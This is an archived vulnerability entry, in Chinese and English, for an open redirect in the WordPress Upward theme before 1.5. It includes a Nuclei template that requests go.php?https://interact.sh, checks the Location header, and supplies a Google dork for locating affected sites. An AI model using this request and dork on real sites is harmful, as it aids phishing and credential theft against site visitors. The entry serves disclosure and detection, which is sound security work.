---
title: 'wp-upward-theme-redirect: WordPress Upward Themes <1.5 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Upward Themes
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-upward-theme-redirect.yaml
biupoc_url: https://poc.biu.life/ti/aPU-fRbg4wiDbMhhUsaIkhMS0wJZKfYkC6KsSzbzBKmq7C83h4YMvPDZtkZgBaXwrpyEdveFNghCx-aJKxzFH34vBzBnVetf0DgzG0q_tRIjhvbQ
references:
- https://cxsecurity.com/issue/WLB-2020030133
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://www.scribd.com/document/750003702/nykaa
- https://cxsecurity.com/cwe/CWE-601
---

# wp-upward-theme-redirect: WordPress Upward Themes <1.5 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aPU-fRbg4wiDbMhhUsaIkhMS0wJZKfYkC6KsSzbzBKmq7C83h4YMvPDZtkZgBaXwrpyEdveFNghCx-aJKxzFH34vBzBnVetf0DgzG0q_tRIjhvbQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Upward Themes
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Upward Themes 1.5 accepts a user-controlled input that specifies a link to an external site, and uses that link in a Redirect. This simplifies phishing attacks. An http parameter may contain a URL value and could cause the web application to redirect the request to the specified URL. By modifying the URL value to a malicious site, an attacker may successfully launch a phishing scam and steal user credentials.

## PoC

```yaml
id: wp-upward-theme-redirect

info:
  name: WordPress Upward Themes <1.5 - Open Redirect
  author: r3Y3r53
  severity: medium
  description: |
    WordPress Upward Themes 1.5 accepts a user-controlled input that specifies a link to an external site, and uses that link in a Redirect. This simplifies phishing attacks. An http parameter may contain a URL value and could cause the web application to redirect the request to the specified URL. By modifying the URL value to a malicious site, an attacker may successfully launch a phishing scam and steal user credentials.
  reference:
    - https://cxsecurity.com/issue/WLB-2020030133
  metadata:
    verified: true
    max-request: 1
    google-query: inurl:"/wp-content/themes/Upward/"
  tags: wordpress,wp-theme,wp,upward,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/Upward/go.php?https://interact.sh"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
# digest: 4b0a00483046022100c05492834087fd1cb08737c5f6072f275a33aba17eb2891226f2d3905312b97a022100a00c9f179b66bc48a3786e5d95a7b5eef5e881234abd8e2af3aa070cd16038ad:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-upward-theme-redirect-wordpress-upward-themes-1-5-open-redirect.yaml`](../../pocs/2025/2025_wp-upward-theme-redirect-wordpress-upward-themes-1-5-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-upward-theme-redirect.yaml
- https://cxsecurity.com/issue/WLB-2020030133
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://www.scribd.com/document/750003702/nykaa
- https://cxsecurity.com/cwe/CWE-601
